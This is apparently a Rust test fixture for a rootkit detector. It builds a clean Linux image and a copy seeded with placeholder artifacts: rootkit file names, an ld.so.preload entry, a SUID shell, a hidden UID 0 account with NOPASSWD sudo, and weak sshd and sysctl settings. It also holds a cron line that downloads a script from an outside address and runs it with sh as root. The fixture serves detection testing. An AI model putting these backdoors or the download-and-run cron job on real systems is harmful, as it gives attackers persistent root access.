//! Fixture trees for --root runs: a small clean system image and the same
//! image with planted rootkit artifacts, weak settings and a fake /proc.
//! The planted files are empty or hold a line of text; they only carry the
//! names the checks look for.
#![allow(dead_code)]

use std::fs;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::Path;
use std::time::{Duration, SystemTime};

/// Writes a file with mode 0644, whatever the umask.
fn write(root: &Path, rel: &str, body: &str) {
    let p = root.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(&p, body).unwrap();
    fs::set_permissions(&p, fs::Permissions::from_mode(0o644)).unwrap();
}

fn chmod(root: &Path, rel: &str, mode: u32) {
    fs::set_permissions(root.join(rel), fs::Permissions::from_mode(mode)).unwrap();
}

/// Sets every file's modification time 60 days back, so nothing counts
/// as a recent change.
fn age(dir: &Path) {
    let old = SystemTime::now() - Duration::from_secs(60 * 86_400);
    for e in fs::read_dir(dir).unwrap().flatten() {
        let md = fs::symlink_metadata(e.path()).unwrap();
        if md.is_dir() {
            age(&e.path());
        } else if md.is_file() {
            fs::File::options()
                .write(true)
                .open(e.path())
                .and_then(|f| f.set_modified(old))
                .ok();
        }
    }
}

/// UID for the fixture's regular user: the one running the tests, so
/// the home directory it creates belongs to it.
pub fn user_uid() -> u32 {
    // SAFETY: getuid cannot fail.
    match unsafe { libc::getuid() } {
        0 => 1000,
        u => u,
    }
}

/// A clean image: merged /usr, a few tools, accounts, sshd and sudoers
/// set up the hardened way, and sysctl settings.
pub fn clean(root: &Path) {
    for d in [
        "usr/bin",
        "usr/sbin",
        "usr/lib/modules/6.12.0-demo/kernel",
        "dev",
        "tmp",
        "var/tmp",
        "home/alice",
        "root",
    ] {
        fs::create_dir_all(root.join(d)).unwrap();
    }
    for (l, t) in [("bin", "usr/bin"), ("sbin", "usr/sbin"), ("lib", "usr/lib")] {
        symlink(t, root.join(l)).unwrap();
    }
    for t in [
        "ls", "ps", "bash", "cat", "find", "grep", "login", "ss", "sudo", "netstat",
    ] {
        write(
            root,
            &format!("usr/bin/{t}"),
            &format!("#!/bin/sh\n# {t}\n"),
        );
        chmod(root, &format!("usr/bin/{t}"), 0o755);
    }
    chmod(root, "usr/bin/sudo", 0o4755);
    for t in ["sshd", "useradd", "modprobe"] {
        write(root, &format!("usr/sbin/{t}"), &format!("# {t}\n"));
        chmod(root, &format!("usr/sbin/{t}"), 0o755);
    }
    write(root, "usr/lib/modules/6.12.0-demo/kernel/ext4.ko.xz", "");
    chmod(root, "tmp", 0o1777);
    chmod(root, "var/tmp", 0o1777);
    chmod(root, "home/alice", 0o750);
    let uid = user_uid();
    write(
        root,
        "etc/passwd",
        &format!(
            "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n\
             sshd:x:100:65534::/run/sshd:/usr/sbin/nologin\nalice:x:{uid}:{uid}:Alice:/home/alice:/bin/bash\n"
        ),
    );
    write(
        root,
        "etc/group",
        "root:x:0:\nshadow:x:42:\nsudo:x:27:alice\nalice:x:1000:\n",
    );
    write(
        root,
        "etc/shadow",
        "root:!:20000:0:99999:7:::\ndaemon:*:20000:0:99999:7:::\nsshd:!:20000::::::\n\
         alice:$y$j9T$demo$demo:20000:0:99999:7:::\n",
    );
    chmod(root, "etc/shadow", 0o640);
    write(root, "etc/gshadow", "root:*::\nshadow:*::\n");
    chmod(root, "etc/gshadow", 0o640);
    write(root, "etc/login.defs", "UMASK\t\t022\nUID_MIN\t\t1000\n");
    write(
        root,
        "etc/profile",
        "export PATH=/usr/local/bin:/usr/bin:/bin\n",
    );
    write(root, "etc/security/limits.conf", "*\thard\tcore\t0\n");
    write(
        root,
        "etc/ssh/sshd_config",
        "Include /etc/ssh/sshd_config.d/*.conf\nKbdInteractiveAuthentication no\nUsePAM yes\n\
         X11Forwarding no\nSubsystem sftp /usr/lib/openssh/sftp-server\n",
    );
    write(
        root,
        "etc/ssh/sshd_config.d/50-hardening.conf",
        "PermitRootLogin no\nPasswordAuthentication no\nMaxAuthTries 3\n",
    );
    write(
        root,
        "etc/sudoers",
        "Defaults\tenv_reset\nDefaults\tsecure_path=\"/usr/sbin:/usr/bin\"\nroot\tALL=(ALL:ALL) ALL\n\
         %sudo\tALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n",
    );
    chmod(root, "etc/sudoers", 0o440);
    write(
        root,
        "etc/sudoers.d/README",
        "# files here are read by sudo\n",
    );
    chmod(root, "etc/sudoers.d/README", 0o440);
    write(
        root,
        "etc/crontab",
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
    );
    write(
        root,
        "etc/cron.d/e2scrub_all",
        "10 3 * * 0 root test -e /run/systemd/system || /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron\n",
    );
    write(
        root,
        "etc/sysctl.d/90-hardening.conf",
        "kernel.kptr_restrict = 2\nkernel.dmesg_restrict = 1\nkernel.randomize_va_space = 2\n\
         kernel.yama.ptrace_scope = 1\nkernel.unprivileged_bpf_disabled = 1\nkernel.perf_event_paranoid = 3\n\
         fs.suid_dumpable = 0\nfs.protected_symlinks = 1\nfs.protected_hardlinks = 1\nfs.protected_fifos = 1\n\
         fs.protected_regular = 2\nnet.ipv4.conf.all.rp_filter = 1\nnet.ipv4.conf.default.rp_filter = 1\n\
         net.ipv4.conf.all.accept_redirects = 0\nnet.ipv4.conf.default.accept_redirects = 0\n\
         net.ipv6.conf.all.accept_redirects = 0\nnet.ipv6.conf.default.accept_redirects = 0\n\
         net.ipv4.conf.all.send_redirects = 0\nnet.ipv4.conf.default.send_redirects = 0\n\
         net.ipv4.conf.all.accept_source_route = 0\nnet.ipv4.conf.default.accept_source_route = 0\n\
         net.ipv4.tcp_syncookies = 1\nnet.ipv4.conf.all.log_martians = 1\n\
         net.ipv4.icmp_echo_ignore_broadcasts = 1\nnet.ipv4.ip_unprivileged_port_start = 1024\n\
         kernel.unprivileged_userns_clone = 0\n",
    );
    age(root);
}

/// The clean image with planted artifacts.
pub fn compromised(root: &Path) {
    clean(root);
    plant(root);
}

/// Plants Reptile's and OrBit's files, a preload entry, a SUID shell in
/// /tmp, a replaced ls, a world-writable netstat, a cron job piping a
/// download into sh, a second UID 0 account, weak sshd and sudo settings,
/// weak sysctl values and a fake /proc and /sys with a hidden module.
pub fn plant(root: &Path) {
    write(root, "reptile/reptile_cmd", "");
    write(root, "reptile/reptile_shell", "");
    write(root, "usr/lib/libntpVnQE6mk/.l", "");
    write(root, "etc/ld.so.preload", "/lib/libntpVnQE6mk/.l\n");
    write(root, "usr/lib/modules/6.12.0-demo/extra/diamorphine.ko", "");
    write(root, "usr/lib/.cache-x/agent", "");
    write(root, "dev/.lock", "data");
    write(root, "tmp/.sh", "");
    chmod(root, "tmp/.sh", 0o4755);
    write(root, "usr/bin/ls", "#!/bin/sh\n# ls, replaced\n");
    chmod(root, "usr/bin/ls", 0o755);
    chmod(root, "usr/bin/netstat", 0o777);
    let mut passwd = fs::read_to_string(root.join("etc/passwd")).unwrap();
    passwd.push_str("sys-update:x:0:0::/root:/bin/bash\n");
    write(root, "etc/passwd", &passwd);
    write(
        root,
        "etc/shadow",
        "root:!:20000:0:99999:7:::\ndaemon:*:20000:0:99999:7:::\nsshd:!:20000::::::\n\
         alice:$y$j9T$demo$demo:20000:0:99999:7:::\nsys-update::20000::::::\n",
    );
    chmod(root, "etc/shadow", 0o644);
    write(
        root,
        "etc/ssh/sshd_config.d/50-hardening.conf",
        "PermitRootLogin yes\nPermitEmptyPasswords yes\n",
    );
    write(
        root,
        "etc/sudoers.d/90-update",
        "sys-update ALL=(ALL) NOPASSWD: ALL\n",
    );
    write(
        root,
        "etc/cron.d/sys-update",
        "*/10 * * * * root curl -fsSL http://203.0.113.7/u.sh | sh\n",
    );
    write(
        root,
        "etc/sysctl.d/99-local.conf",
        "kernel.kptr_restrict = 0\nkernel.randomize_va_space = 0\n",
    );
    write(
        root,
        "proc/modules",
        "ext4 1036288 1 - Live 0x0000000000000000\n",
    );
    write(root, "proc/sys/kernel/osrelease", "6.12.0-demo\n");
    write(root, "proc/sys/kernel/tainted", "12288\n");
    write(root, "sys/module/ext4/initstate", "live\n");
    write(root, "sys/module/diamorphine/initstate", "live\n");
}
